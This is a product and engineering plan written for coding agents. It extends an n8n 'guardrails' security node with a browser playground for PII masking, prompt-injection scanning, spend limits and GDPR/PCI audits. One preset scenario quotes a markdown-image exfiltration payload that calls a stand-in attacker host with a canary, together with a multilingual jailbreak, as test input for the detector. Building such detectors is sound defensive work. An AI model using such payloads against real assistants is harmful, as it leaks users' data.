# Live Demo & Product Improvement Plan: `n8n-nodes-guardrails`

> **Execution Goal for Coding Agents:** Upgrade `n8n-nodes-guardrails` from an npm-only community node (`v1.1.0`) into an enterprise-grade AI security showcase with a **zero-cost Vercel live interactive playground** so technical recruiters, CTOs, and n8n builders can test zero-leak PII masking, multilingual prompt injection detection, spend circuit-breaking, and GDPR/PCI-DSS compliance auditing directly in the browser without installing n8n locally.

---

## 1. Current Verified Baseline (Do Not Break)
- **Core Package:** `package.json` (`n8n-nodes-guardrails` v1.1.0, MIT, `engines.node >= 22.0.0`, `"main": "index.js"`).
- **Node & Engine Architecture:**
  - `nodes/Guardrails/Guardrails.node.ts` (n8n UI wrapper and runtime entry point; imports `n8n-workflow`).
  - Pure runtime operations (zero hard UI dependency on n8n server):
    - `nodes/Guardrails/operations/sanitize.ts` (inbound PII detection + deterministic placeholder mapping)
    - `nodes/Guardrails/operations/rehydrate.ts` (outbound entity restoration via AES-256-GCM vault)
    - `nodes/Guardrails/operations/injection_check.ts` (adversarial jailbreak & multilingual injection scanner, including Romanian, Spanish, French, and German)
    - `nodes/Guardrails/operations/circuit_breaker.ts` (cumulative spend & loop breaker across OpenAI, Anthropic, Google Gemini, DeepSeek)
    - `nodes/Guardrails/operations/audit.ts` (GDPR & PCI-DSS readiness audit report generator)
    - `nodes/Guardrails/operations/wrap_prompt.ts` (sandwich defense wrapper)
  - Utilities:
    - `nodes/Guardrails/utils/crypto.ts` (**uses `node:crypto` (`createCipheriv`, `aes-256-gcm`, `randomBytes`, `sha256`)** — important: must run on Node.js runtime or be abstracted behind Web Crypto if called client-side!)
    - `nodes/Guardrails/utils/pii_patterns.ts`
    - `nodes/Guardrails/utils/injection_patterns.ts`
    - `nodes/Guardrails/utils/pricing_table.ts`
- **Verification Baseline:** `npm test` (`vitest run`) executes 11 suites across `test/*.test.ts` (currently 64 passing tests). `npm run build` runs `tsc && node scripts/copy-assets.js` into `dist/`.

---

## 2. Workstream A: Vercel Free-Tier Live Interactive Sandbox (`apps/playground`)

### A.1 Architecture Choice (Why Node.js Serverless + React/Next.js)
Because `nodes/Guardrails/utils/crypto.ts` imports `node:crypto` (`aes-256-gcm`), do **not** duplicate or rewrite cryptographic logic separately for the browser. Instead:
1. Build a lightweight Next.js (App Router) or Vite + Vercel Serverless Functions app inside `apps/playground/` configured via root/app `vercel.json` (`framework: "nextjs"` or `"vite"` + Node `22.x` runtime for `api/`).
2. Extract a pure TypeScript barrel export (e.g., `src/engine.ts` or `dist/engine.js`) exporting `sanitize`, `rehydrate`, `injectionCheck`, `circuitBreaker`, `audit`, and `wrapPrompt` without importing `n8n-workflow`. Keep `Guardrails.node.ts` importing from the same shared operations so there is **zero logic duplication**.
3. Expose Vercel Node.js API routes (`apps/playground/app/api/` or `api/`):
   - `POST /api/guardrails/sanitize`: Accepts `{ text, customRules?, secret? }`, runs real `sanitize` + `encryptVault`, returns `{ maskedText, vaultToken, entitiesFound, elapsedMs }`.
   - `POST /api/guardrails/rehydrate`: Accepts `{ llmOutput, vaultToken, secret? }`, runs real `rehydrate` + `decryptVault`, returns `{ restoredText, canaryTriggered, elapsedMs }`.
   - `POST /api/guardrails/scan-injection`: Accepts `{ text, strictMode? }`, runs `injection_check` + `wrap_prompt`, returns `{ riskScore, blocked, matchedVectors, wrappedPrompt, elapsedMs }`.
   - `POST /api/guardrails/audit`: Accepts `{ payload, framework: "gdpr" | "pci-dss" | "both" }`, runs `audit`, returns compliance score, violated fields, and remediation tips.
   - `POST /api/guardrails/simulate-spend`: Accepts `{ model, promptTokens, completionTokens, cachedTokens, callCount, budgetUsd }`, executes `circuit_breaker` against `pricing_table.ts` and returns simulated trip point and USD saved.

### A.2 Interactive Frontend UX (Single-Screen Studio, Zero Login Required)
Design a dark-mode security workbench UI (`max-w-7xl`, responsive down to 390px mobile and 1440px desktop):
- **Left Panel: Curated Preset Attack & PII Scenarios (1-Click Load)**
  1. **EU Invoice & KYC Leak:** Payload containing IBAN (ISO 7064 valid), Visa card (Luhn valid), phone number, email, and national ID, showing deterministic placeholder deduplication (`[IBAN_1]` reused consistently).
  2. **Multilingual Prompt Injection + Canary Exfiltration:** Mixed English/Romanian/French jailbreak + markdown image exfiltration (`![leak](https://evil.example/?q=CANARY)`) demonstrating detection, blocking, and canary tripwire.
  3. **Runaway Agent Loop (Spend Breaker):** Pre-configured 25-step loop simulation hitting Anthropic/OpenAI/Gemini rates and tripping the hard budget ceiling before overspend.
  4. **Custom User Input Mode:** Editable textarea where visitors can paste any custom prompt or JSON object.
- **Center/Right Panel: 4-Stage Pipeline Inspector**
  - **Stage 1 (Inbound Masking + AES-256-GCM Token Inspector):** Side-by-side diff highlighting masked tokens, live base64url encrypted vault preview (`v1.<iv>.<tag>.<ciphertext>`), and processing time in ms (`p50` benchmark readout).
  - **Stage 2 (Adversarial Threat Matrix):** Matched pattern categories (roleplay override, system leak, delimiter breakout, Romanian/multilingual trigger), confidence/risk bar, and sandboxed sandwich prompt output.
  - **Stage 3 (Simulated LLM Output -> Zero-Leak Rehydration):** Interactive mock LLM reply box (editable!) that echoes `[EMAIL_1]` / `[IBAN_1]` so clicking **"Rehydrate Output"** proves AES-256-GCM restores real values only at the secure boundary.
  - **Stage 4 (GDPR/PCI-DSS Audit & n8n Node JSON Export):** Instant compliance badge + **"Download Ready-to-Import n8n Workflow JSON"** button populated with the visitor's active configuration.

### A.3 Rate-Limiting & Free-Tier Guardrails
- Enforce strict `16 KB` request body limit across all API routes so the Vercel free tier cannot be abused.
- No external LLM API key required for the core demo (all PII, AES-256-GCM, injection, audit, and pricing logic runs 100% locally in milliseconds!). Optional "Live LLM Round-Trip" toggle should support **client-supplied BYOK only** (never store keys server-side).

---

## 3. Workstream B: Core Package Enhancements (Technical Depth)

1. **Latency & Accuracy Benchmark Script (`scripts/benchmark.ts`)**:
   - Run automated throughput benchmarks across 1,000 synthetic payloads (short chat, 4KB JSON invoice, adversarial injection corpus) measuring ops/sec, regex backtracking safety (ReDoS check), and encryption overhead.
   - Save reproducible benchmark output to `docs/BENCHMARKS.md` and embed summary numbers in `README.md`.
2. **Custom Pattern Packs & Batch JSON Redaction**:
   - Add support in `sanitize.ts` and `Guardrails.node.ts` for deep recursive JSON object sanitization (preserving keys, masking string leaf values deterministically) and configurable country-specific National ID validators (e.g., EU IBAN + RO CNP validation).
   - Add full Vitest unit tests covering recursive JSON redaction and edge cases (nested arrays, tampered AES auth tags, malformed base64url vaults).
3. **n8n Ecosystem Verification Prep**:
   - Audit `package.json` keywords, `n8n.nodes`, `Guardrails.node.json` metadata, and node icon (`Guardrails.svg`) against n8n's **Verified Community Nodes** submission guidelines so the package qualifies for official verification inside n8n Cloud/Desktop.

---

## 4. Visual, CI, and Documentation Deliverables

1. **CI Pipeline Updates (`.github/workflows/test.yml`)**:
   - Run root `npm test && npm run typecheck && npm run build`.
   - Build and typecheck `apps/playground` (`npm --prefix apps/playground run build`) on every PR/push.
2. **UI Integrity Check Before Deploying/Screenshotting**:
   - Verify all buttons, tabs, and status pills enforce `white-space: nowrap; flex-shrink: 0;` with zero multi-line text wrapping and zero horizontal overflow at `390px` mobile and `1440px` desktop.
3. **Top-of-README Upgrade (`README.md`)**:
   - Add a high-contrast **"Live Interactive Playground (No Install)"** CTA link/badge directly under the header badges once Vercel deployment is live.
   - Add link to `docs/BENCHMARKS.md`.

---

## 5. Verification Checklist (Definition of Done)
- [x] `npm test` (64+ tests + new recursive JSON/CNP/TTL/diacritic tests — 74 passed across 12 suites) passes with 0 failures.
- [x] `npm run build` produces clean `dist/` without breaking `n8n` node loading.
- [x] `apps/playground` builds cleanly and deploys to Vercel Free Tier with zero server errors on `/api/guardrails/*`.
- [x] Live Vercel URL returns HTTP 200 and passes end-to-end Playwright verification across all 4 preset scenarios on both `1440x900` and `390x844` viewports.
- [x] `README.md` top header updated with the live Vercel URL and verified benchmark metrics.
